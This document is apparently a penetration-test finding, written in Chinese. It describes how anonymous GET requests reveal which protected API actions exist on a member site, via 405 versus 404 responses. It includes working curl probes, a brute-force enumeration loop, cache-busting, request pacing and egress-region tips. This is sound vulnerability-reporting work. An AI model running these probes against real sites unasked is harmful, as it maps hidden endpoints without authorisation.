# MemberSite /api/&lt;Controller&gt;/&lt;Action&gt; 匿名 405-vs-404 路由存在性 oracle

## 一句话

`/api/*` 的授权（PerimeterX 挑战门，`errorCode: 114`）**只对路由允许的方法（POST）生效**。
非 POST 方法在授权之前就完成路由匹配，于是：

| 情形 | 状态码 | 关键头 | body |
|---|---|---|---|
| controller/action **存在** | `405` | `allow: POST`、`x-exception-info: O2\|405`、`x-middleware-rewrite: http://membersite-bf-b1.api/api/...`、`server: Byte-nginx`；**无** `x-auth-error` | `content-length: 0` |
| controller/action **不存在** | `404` | **无** `allow` 头、`server: PWS/8.3.1.0.8` | `content-length: 0` |
| 同一 action 用 POST（门生效） | `401` | `x-auth-error: true`、`x-exception-info: O2\|401` | `196B {"errorCode":114,"message":"Challenge Default Error"}` |

两档零交叉 ⇒ 匿名者零凭据可逐名判定受保护 action 是否存在。

## 前置条件

- MemberSite 系多品牌会员站：Next.js middleware 前置 + 内网 ASP.NET Core 后端（`membersite-bf-b1.api`），`x-site-id` 分发（本实例 `101`）
- 零账号 / 零 Cookie / 零 token / 零 Authorization
- **出口地域必须落在该站的 POP**：欧洲出口会 `301` 到另一品牌域，必须换 US/CA 等出口，否则全量 301 假阴性
- 通道：`curl --noproxy '*'` 直连，或裸 TCP 代理（本实例 mihomo `127.0.0.1:17890`）。平台录制代理对本类目标常不可用（TLS EOF / 改写响应）
- 每条请求带**唯一 `cb=`** 参数（防边缘缓存），间隔 **≥2.2s**

## ① 三条基线（必须先跑，确认「路由先于授权」这个前提成立）

```bash
H='https://<brand-host>'; SID=101
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# A. 存在的受保护 action，匿名 GET
curl -sk --noproxy '*' -A "$UA" -H "x-site-id: $SID" -D - \
  "$H/api/AccountStrict/GetCustProfile?cb=181856004"
#   → HTTP/2 405 / content-length: 0 / allow: POST / x-exception-info: O2|405
#     x-middleware-rewrite: http://membersite-bf-b1.api/api/AccountStrict/GetCustProfile?cb181856004=1
#     server: Byte-nginx            ← 注意：无 x-auth-error

# B. 不存在的 action，匿名 GET
curl -sk --noproxy '*' -A "$UA" -H "x-site-id: $SID" -D - \
  "$H/api/AccountStrict/NoSuchAct124418?cb=578794902"
#   → HTTP/2 404 / content-length: 0 / 无 allow 头 / server: PWS/8.3.1.0.8

# C. 同一 action 用 POST（门生效的正向对照）
curl -sk --noproxy '*' -A "$UA" -H "x-site-id: $SID" -H 'Content-Type: application/json' \
  -X POST "$H/api/AccountStrict/GetCustProfile?cb=892123412" -d '{}' -D -
#   → HTTP/2 401 / 196B / {"errorCode":114,"message":"Challenge Default Error"}
#     x-auth-error: true / x-exception-info: O2|401
```

三条同时成立才继续：**405 带 allow 且无 x-auth-error**、**404 无 allow**、**POST 落 114 门**。

## ② 四族成对对照（排除单节点伪影）

同一批、同一通道、405 与 404 零交叉，且两个状态码分别落在两个 CDN 家族（`Byte-nginx` 与 `PWS/8.3.1.0.8`），说明跨边缘一致：

```
GET /api/AccountStrict/GetCustProfile → 405 allow: POST   ／ GET /api/AccountStrict/NoSuchAct124418 → 404
GET /api/Payment/GetDepositInfoRecent → 405 allow: POST   ／ GET /api/Payment/NoSuchAct124418      → 404
GET /api/Vip/GetAllVipLevels          → 405 allow: POST   ／ GET /api/Vip/NoSuchAct124418          → 404
GET /api/Risk/Detect                  → 405 allow: POST   ／ GET /api/Risk/GetRiskDetect           → 404
```

## ③ 判据为什么成立（三条独立证据）

1. 405/404 响应**均不含** `x-auth-error: true`，而同一 action 的 POST 恒为 `401 / 196B / errorCode 114 / x-auth-error: true`
2. 405 带 `x-exception-info: O2|405`，与门的 `O2|401` 属**同一上游 .NET 层前缀族**（同一异常戳记格式，说明都在后端生成，不是边缘伪造）
3. 405 的 `x-middleware-rewrite` **逐字符回显**请求路径（含 `cb=`），证明请求已穿透 Next.js middleware 抵达内网 `membersite-bf-b1.api`，不是边缘短路

## ④ 实战：零凭据穷举一个控制器的 action 集合

```bash
for A in Detect DetectV2 GetRisk GetRiskDetect GetBlackbox Blackbox Evaluate Check Verify \
         Register Submit Report GetResult Result RiskCheck GetDeviceInfo DeviceInfo GetSnare; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -H "x-site-id: $SID" \
    -w "$A %{http_code} %{size_download}\n" "$H/api/Risk/$A?cb=$RANDOM"
  sleep 2.2
done
```

实测结果（20 个候选名）：

```
Detect        → 405 allow: POST          （存在）
其余 17 个     → 404                     （不存在：DetectV2 / GetRisk / GetRiskDetect / GetBlackbox /
                                          Blackbox / Evaluate / Check / Verify / Register / Submit /
                                          Report / GetResult / Result / RiskCheck / GetDeviceInfo /
                                          DeviceInfo / GetSnare）
Snare         → 首次 000（TLS EOF），按规则重试 2 次均 404
```

## ⑤ 方法覆盖矩阵（这条只能拿存在性，拿不到数据）

| 方法 | 结果 |
|---|---|
| `GET` / `PUT` / `PATCH` / `DELETE` / `HEAD` `/api/Risk/Detect` | 全 `405` + `allow: POST`，均**无** `x-auth-error` |
| `OPTIONS` `/api/Risk/Detect`（`Origin: evil.example.com` + `Access-Control-Request-Method: POST`） | `204`，响应中**无任何** `access-control-allow-origin` 头 |

⇒ 非 POST 方法一律停在路由层，触达不到业务逻辑，因此本缺口**只泄露「存在性」布尔量**，不带来取数或执行能力。

## 影响与边界（如实）

- 匿名者零凭据即可逐名判定受保护 action 是否存在：不消耗认证状态、不触发风控计数、观察期内无频控。
- 真正价值在**测绘**：发现前端 bundle 之外的隐藏 / 未发布 / 管理类 action —— 是「前端逆向出端点清单」之外的独立手段，可绕过 114 挑战门对受保护面的遮蔽（先 GET 判活，再对命中的 action 换允许方法走后续验证）。
- 仅泄露存在性布尔量，不含参数、不含数据、无取数或执行能力 ⇒ **low**。
- 未做任何写操作，未尝试绕过 114 门本身。

## 常见失败原因

1. **走了会改写响应的代理** → 405/404 全同形或全 200；改裸 TCP / `--noproxy '*'`
2. **出口地域不对** → 全量 `301` 到另一品牌域；换 US/CA 等 POP 再测
3. **用 POST 探测** → 一律 `401 / 114`，看起来像「所有 action 都存在」；判存在性必须用**非允许方法**（GET）
4. **405 也带 `x-auth-error: true`** → 说明该实例的门在路由之前，**本结论不成立**，立即停
5. **边缘缓存** → 同一 URL 重复打回同形；每条带唯一 `cb=`
6. **单次 000 / TLS EOF** → 通道问题不是阴性结论，重试 2 次再记 404
7. **OPTIONS 回 204 就以为有 CORS** → 需看有没有 `access-control-allow-origin`，本实例没有

## 证伪条件

若「已存在」与「不存在」的 action 在 GET 下的状态码或 `allow` 头无差异，或 405 也带 `x-auth-error: true`，则本条结论不成立。已在四族八次成对对照中稳定观测，405 响应逐条核对无 `x-auth-error`。

## 证据落盘

2026-11-12 23:05~23:12 UTC，原始响应头/体：
`/root/artex/data/tasks/241/i124418/h_ge_*.txt`、`h_risk_*.txt`、`h_m_*.txt`、`h_getdetect.txt`、`p2.out`、`p5.out`、`p6.out`、`p7.out`、`SUMMARY.txt`
（信道：mihomo 裸 TCP `127.0.0.1:17890`，不经 mitmproxy 录制，故无 traffic_refs）